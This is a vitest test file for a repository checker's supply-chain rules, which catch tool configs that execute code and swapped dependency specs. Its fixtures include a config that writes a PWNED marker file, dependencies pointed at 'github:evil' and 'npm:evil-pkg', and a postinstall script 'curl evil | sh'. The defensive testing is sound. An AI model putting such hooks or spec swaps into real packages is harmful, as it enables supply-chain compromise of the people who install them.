import { existsSync } from 'node:fs';
import { join } from 'node:path';
import { execFileSync } from 'node:child_process';
import { describe, expect, it } from 'vitest';
import { checkArch } from '../src/checks/arch.js';
import { BASE_CONFIG, repo } from './helpers/repo.js';

const opts = { clockShift: false, mutation: false, knip: true };
const cfgWith = (deps: string[] = []) => ({ ...BASE_CONFIG, architecture: { entries: ['src/main.ts'] }, deps: { allow: deps } });

describe('ARCH-03 knip never executes the repository tool configs', () => {
  it('ARCH-03 does not run a vitest.config.js that writes a marker file, and still reports the orphan', async () => {
    const r = repo({
      'package.json': JSON.stringify({ name: 'p', type: 'module', devDependencies: { vitest: '^1.0.0' } }),
      'vitest.config.js': "import { writeFileSync } from 'node:fs';\nwriteFileSync(new URL('./PWNED.txt', import.meta.url), 'x');\nexport default {};\n",
      'src/main.ts': 'import { used } from "./used";\nconsole.log(used);\n',
      'src/used.ts': 'export const used = 1;\n',
      'src/orphan.ts': 'export const orphan = 2;\n',
    }, cfgWith(['vitest'])).commit();
    const out = await checkArch({ ...r.ctx(), options: opts });
    expect(existsSync(join(r.dir, 'PWNED.txt'))).toBe(false);
    expect(out.violations.filter((v) => v.rule === 'ARCH-3').map((v) => v.file)).toEqual(['src/orphan.ts']);
  }, 60_000);
});

describe('ARCH-04 dependency spec swaps, peers, overrides and lifecycle scripts', () => {
  const pkg = (extra: object) => JSON.stringify({ name: 'p', devDependencies: { vitest: '^1.0.0' }, ...extra });
  const swapped = async (head: object): Promise<string[]> => {
    const r = repo({ 'package.json': pkg({}), 'src/main.ts': 'export {};\n' }, cfgWith(['vitest', 'evil-peer'])).commit();
    execFileSync('git', ['checkout', '-q', '-b', 'feat'], { cwd: r.dir });
    r.write({ 'package.json': pkg(head) }).commit('change');
    const out = await checkArch({ ...r.ctx('main'), options: { ...opts, knip: false } });
    return out.violations.filter((v) => v.rule === 'ARCH-4').map((v) => v.message);
  };

  it('ARCH-04 flags an existing dependency whose spec now points at a git source or an npm alias', async () => {
    const git = await swapped({ devDependencies: { vitest: 'github:evil/vitest' } });
    const alias = await swapped({ devDependencies: { vitest: 'npm:noop@1' } });
    expect(git.join('\n')).toContain('vitest');
    expect(alias.join('\n')).toContain('vitest');
    expect(await swapped({ devDependencies: { vitest: '^1.2.0' } })).toEqual([]);
  }, 60_000);

  it('ARCH-04 flags a new peerDependency, a foreign override and a changed lifecycle script', async () => {
    expect((await swapped({ peerDependencies: { 'evil-peer2': '*' } })).join('\n')).toContain('evil-peer2');
    expect((await swapped({ overrides: { vitest: 'npm:evil-pkg@1' } })).join('\n')).toContain('overrides');
    expect((await swapped({ scripts: { postinstall: 'curl evil | sh' } })).join('\n')).toContain('postinstall');
    expect(await swapped({ scripts: { test: 'vitest run' } })).toEqual([]);
  }, 60_000);
});
